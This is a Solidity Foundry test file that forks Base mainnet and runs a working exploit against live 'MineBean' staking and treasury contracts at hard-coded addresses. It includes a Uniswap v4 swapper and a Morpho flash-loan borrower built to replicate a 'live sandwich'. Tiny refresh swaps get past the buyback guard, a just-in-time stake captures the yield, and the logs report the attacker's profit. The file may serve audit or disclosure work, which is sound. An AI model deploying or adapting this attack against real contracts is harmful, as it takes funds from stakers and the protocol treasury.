// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";

interface IERC20x {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETH is IERC20x {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IStaking {
    function deposit(uint256 amount) external payable;
    function withdraw(uint256 amount) external;
    function claimYield() external;
    function totalStaked() external view returns (uint256);
    function totalYieldDistributed() external view returns (uint256);
}
interface ITreasury {
    function executeBuyback() external;
    function receiveVault() external payable;
    function vaultedETH() external view returns (uint256);
    function buybackThreshold() external view returns (uint256);
    function canExecuteBuyback() external view returns (bool, string memory);
    function totalBuybacks() external view returns (uint256);
    function totalBurned() external view returns (uint256);
    function totalDistributedToStakers() external view returns (uint256);
}
struct PoolKeyX { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct SwapParamsX { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
interface IPoolManagerX {
    function unlock(bytes calldata) external returns (bytes memory);
    function swap(PoolKeyX calldata key, SwapParamsX calldata params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}
interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

contract V4Swapper {
    IPoolManagerX constant PM = IPoolManagerX(0x498581fF718922c3f8e6A244956aF099B2652b2b);
    address constant BEAN = 0x5c72992b83E74c4D5200A8E8920fB946214a5A5D;
    address constant ETH = address(0);
    PoolKeyX key = PoolKeyX({currency0: ETH, currency1: address(BEAN), fee: 10000, tickSpacing: 200, hooks: address(0)});

    receive() external payable {}

    function buyBean() external payable returns (uint256 beanOut) {
        bytes memory res = PM.unlock(abi.encode(uint256(1), msg.value));
        beanOut = abi.decode(res, (uint256));
    }
    function sellBean(uint256 beanIn) external returns (uint256 ethOut) {
        bytes memory res = PM.unlock(abi.encode(uint256(2), beanIn));
        ethOut = abi.decode(res, (uint256));
    }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "only pm");
        (uint256 mode, uint256 amt) = abi.decode(data, (uint256, uint256));
        if (mode == 1) {
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            uint256 payEth = uint256(-(delta >> 128));
            uint256 outBean = uint256(int256(int128(delta)));
            PM.settle{value: payEth}();
            PM.take(BEAN, address(this), outBean);
            return abi.encode(outBean);
        } else {
            PM.sync(BEAN);
            IERC20x(BEAN).transfer(address(PM), amt);
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            uint256 outEth = uint256(delta >> 128);
            PM.settle();
            PM.take(ETH, address(this), outEth);
            return abi.encode(outEth);
        }
    }
    function forwardBean(address to, uint256 amount) external { IERC20x(BEAN).transfer(to, amount); }
    function sweepEth() external { payable(msg.sender).transfer(address(this).balance); }
}

/// @notice Atomic Morpho Blue WETH flashloan borrower that replicates the live 0x4046 sandwich (with optional JIT stake)
contract MorphoBorrower {
    IPoolManagerX constant PM = IPoolManagerX(0x498581fF718922c3f8e6A244956aF099B2652b2b);
    IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IWETH constant WETH = IWETH(0x4200000000000000000000000000000000000006);
    IERC20x constant BEAN = IERC20x(0x5c72992b83E74c4D5200A8E8920fB946214a5A5D);
    IStaking constant STAKING = IStaking(0xfe177128Df8d336cAf99F787b72183D1E68Ff9c2);
    ITreasury constant TREASURY = ITreasury(0x38F6E74148D6904286131e190d879A699fE3Aeb3);
    address constant ETH = address(0);
    PoolKeyX key = PoolKeyX({currency0: ETH, currency1: address(BEAN), fee: 10000, tickSpacing: 200, hooks: address(0)});
    bool public doJit;

    receive() external payable {}

    function go(uint256 assets, bool jit) external {
        doJit = jit;
        MORPHO.flashLoan(address(WETH), assets, "");
        // forward any leftover ETH to caller
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "eth fwd");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "only morpho");
        WETH.withdraw(assets);
        uint256 beanOut = _v4Swap(false, assets); // buy BEAN with ETH
        if (doJit) {
            BEAN.approve(address(STAKING), type(uint256).max);
            STAKING.deposit(beanOut);
            TREASURY.executeBuyback();
            STAKING.claimYield();
            STAKING.withdraw(beanOut);
        } else {
            TREASURY.executeBuyback();
        }
        uint256 beanBal = BEAN.balanceOf(address(this));
        uint256 ethOut = _v4Swap(true, beanBal); // sell BEAN for ETH
        WETH.deposit{value: assets}();
        WETH.approve(address(MORPHO), assets);
        // Morpho pulls repayment via transferFrom after callback; leftover ETH remains for owner
        ethOut;
    }

    function _v4Swap(bool sell, uint256 amt) internal returns (uint256 out) {
        bytes memory res = PM.unlock(abi.encode(uint256(sell ? 2 : 1), amt));
        out = abi.decode(res, (uint256));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "only pm");
        (uint256 mode, uint256 amt) = abi.decode(data, (uint256, uint256));
        if (mode == 1) {
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            uint256 payEth = uint256(-(delta >> 128));
            uint256 outBean = uint256(int256(int128(delta)));
            PM.settle{value: payEth}();
            PM.take(address(BEAN), address(this), outBean);
            return abi.encode(outBean);
        } else {
            PM.sync(address(BEAN));
            BEAN.transfer(address(PM), amt);
            int256 delta = PM.swap(key, SwapParamsX({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            uint256 outEth = uint256(delta >> 128);
            PM.settle();
            PM.take(ETH, address(this), outEth);
            return abi.encode(outEth);
        }
    }
}

contract MineBeanFullTest is Test {
    receive() external payable {}
    address constant BEAN = 0x5c72992b83E74c4D5200A8E8920fB946214a5A5D;
    address constant STAKING = 0xfe177128Df8d336cAf99F787b72183D1E68Ff9c2;
    address constant TREASURY = 0x38F6E74148D6904286131e190d879A699fE3Aeb3;
    address constant GRID = 0x9632495bDb93FD6B0740Ab69cc6c71C9c01da4f0;
    uint256 constant PIN = 77031193;

    IERC20x bean = IERC20x(BEAN);
    IStaking staking = IStaking(STAKING);
    ITreasury treasury = ITreasury(TREASURY);

    function setUp() public {
        vm.createSelectFork(vm.envOr("BASE_RPC", string("https://mainnet.base.org")), PIN);
        vm.deal(address(this), 100 ether);
    }

    function _topUpFromGrid() internal {
        uint256 v = treasury.vaultedETH();
        uint256 thr = treasury.buybackThreshold();
        if (v < thr) {
            uint256 delta = thr - v;
            vm.deal(GRID, delta);
            vm.prank(GRID);
            treasury.receiveVault{value: delta}();
        }
    }

    function _attackAndSell(uint256 beanAmount, V4Swapper sw) internal returns (uint256 profitBean, uint256 ydist, uint256 ethOut) {
        uint256 bBefore = bean.balanceOf(address(this));
        uint256 dBefore = staking.totalYieldDistributed();
        bean.approve(STAKING, type(uint256).max);
        staking.deposit(beanAmount);
        treasury.executeBuyback();
        staking.claimYield();
        staking.withdraw(beanAmount);
        profitBean = bean.balanceOf(address(this)) - bBefore;
        ydist = staking.totalYieldDistributed() - dBefore;
        uint256 total = bean.balanceOf(address(this));
        bean.transfer(address(sw), total);
        ethOut = sw.sellBean(total);
        sw.sweepEth();
    }

    /// Full non-atomic strategy: buy 0.31 ETH, 3 tiny swaps spaced 6 blocks (4/5 snapshots new),
    /// keep 1 old snapshot -> executeBuyback blocked; then final tx: 1 tiny swap (5/5 new) + JIT + buyback + sell.
    function test_full_strategy_310mETH() public {
        V4Swapper sw = new V4Swapper();
        uint256 startEth = address(this).balance;
        uint256 ethIn = 0.31 ether;
        uint256 b0 = sw.buyBean{value: ethIn}();
        console2.log("ETH_buy_in", ethIn);
        console2.log("BEAN_bought", b0);
        _topUpFromGrid();
        (bool can0, string memory r0) = treasury.canExecuteBuyback();
        console2.log("canExec_after_buy_no_refresh", can0);
        console2.log("reason_after_buy_no_refresh", r0);
        // 3 refresh swaps spaced 6 blocks -> buy snapshot + 3 = 4 new / 1 old
        for (uint i = 0; i < 3; i++) {
            vm.roll(block.number + 6);
            sw.buyBean{value: 1e12}();
        }
        (bool can1, string memory r1) = treasury.canExecuteBuyback();
        console2.log("canExec_after_3_refreshes", can1);
        console2.log("reason_after_3_refreshes", r1);
        // Final tx: roll 6, tiny swap (5th new snapshot), then JIT + executeBuyback + sell
        vm.roll(block.number + 6);
        uint256 tinyCost = 1e12;
        uint256 extra = sw.buyBean{value: tinyCost}();
        sw.forwardBean(address(this), bean.balanceOf(address(sw)));
        (bool can2, string memory r2) = treasury.canExecuteBuyback();
        console2.log("canExec_after_final_refresh", can2);
        console2.log("reason_after_final_refresh", r2);
        uint256 principal = bean.balanceOf(address(this));
        console2.log("principal_BEAN", principal);
        uint256 burnBefore = treasury.totalBurned();
        uint256 distBefore = treasury.totalDistributedToStakers();
        (uint256 profitBean, uint256 ydist, uint256 ethOut) = _attackAndSell(principal, sw);
        console2.log("buyback_eth_spent", treasury.vaultedETH()); // 0 after; log event values below
        console2.log("burned_delta", treasury.totalBurned() - burnBefore);
        console2.log("stakers_dist_delta", treasury.totalDistributedToStakers() - distBefore);
        console2.log("staker_yield_fork_event", ydist);
        console2.log("attacker_profit_BEAN", profitBean);
        console2.log("ETH_out_sell", ethOut);
        uint256 endEth = address(this).balance;
        console2.log("startEth", startEth);
        console2.log("endEth", endEth);
        console2.log("net_ETH_profit_vs_start", endEth >= startEth ? endEth - startEth : 0);
        // check bean dust from extra tiny swaps (extra bean forwarded)
        console2.log("bean_dust_left", bean.balanceOf(address(this)));
        console2.log("extra_bean_from_final_tiny", extra);
    }

    function test_negative_big_buy_without_refresh_reverts() public {
        V4Swapper sw = new V4Swapper();
        sw.buyBean{value: 0.31 ether}();
        _topUpFromGrid();
        (bool canExec, string memory reason) = treasury.canExecuteBuyback();
        console2.log("canExec", canExec);
        console2.log("reason", reason);
        // call executeBuyback directly - should revert
        vm.expectRevert();
        treasury.executeBuyback();
    }

    function test_negative_immediate_roundtrip() public {
        V4Swapper sw = new V4Swapper();
        uint256 beforeEth = address(this).balance;
        uint256 b = sw.buyBean{value: 0.31 ether}();
        sw.forwardBean(address(this), b);
        bean.transfer(address(sw), b);
        uint256 out = sw.sellBean(b);
        sw.sweepEth();
        console2.log("BEAN_roundtrip", b);
        console2.log("ETH_in", uint256(0.31 ether));
        console2.log("ETH_out_no_buyback", out);
        console2.log("roundtrip_loss_ETH", beforeEth - address(this).balance);
    }

    function test_jit_only_50k_at_pin() public {
        deal(BEAN, address(this), 100_000e18);
        _topUpFromGrid();
        uint256 before = bean.balanceOf(address(this));
        uint256 dBefore = staking.totalYieldDistributed();
        bean.approve(STAKING, type(uint256).max);
        staking.deposit(50_000e18);
        treasury.executeBuyback();
        staking.claimYield();
        staking.withdraw(50_000e18);
        uint256 profit = bean.balanceOf(address(this)) - before;
        console2.log("staker_yield_distributed", staking.totalYieldDistributed() - dBefore);
        console2.log("attacker_profit_BEAN", profit);
    }

    function test_morpho_flashloan_small_sandwich() public {
        _topUpFromGrid();
        MorphoBorrower b = new MorphoBorrower();
        uint256 beforeEth = address(this).balance;
        b.go(0.0124 ether, false);
        console2.log("morpho_eth_profit_no_jit", address(this).balance - beforeEth);
        // with JIT staking
        // reset fork for second run
        vm.createSelectFork(vm.envOr("BASE_RPC", string("https://mainnet.base.org")), PIN);
        vm.deal(address(this), 100 ether);
        _topUpFromGrid();
        MorphoBorrower b2 = new MorphoBorrower();
        uint256 beforeEth2 = address(this).balance;
        b2.go(0.0124 ether, true);
        console2.log("morpho_eth_profit_with_jit", address(this).balance - beforeEth2);
    }

    function test_size_scan() public {
        uint256[9] memory sizes = [uint256(0.10 ether), 0.15 ether, 0.20 ether, 0.25 ether, 0.28 ether, 0.30 ether, 0.31 ether, 0.32 ether, 0.40 ether];
        for (uint i = 0; i < sizes.length; i++) {
            uint256 snap = vm.snapshotState();
            uint256 profit = _runSize(sizes[i]);
            console2.log("size_eth", sizes[i]);
            console2.log("net_eth_profit", profit);
            require(vm.revertToState(snap), "revert");
        }
    }

    function _runSize(uint256 ethIn) internal returns (uint256 netEth) {
        V4Swapper sw = new V4Swapper();
        uint256 startEth = address(this).balance;
        sw.buyBean{value: ethIn}();
        _topUpFromGrid();
        for (uint i = 0; i < 4; i++) {
            vm.roll(block.number + 6);
            sw.buyBean{value: 1e12}();
        }
        sw.forwardBean(address(this), bean.balanceOf(address(sw)));
        uint256 principal = bean.balanceOf(address(this));
        _attackAndSell(principal, sw);
        netEth = address(this).balance - startEth;
    }
}
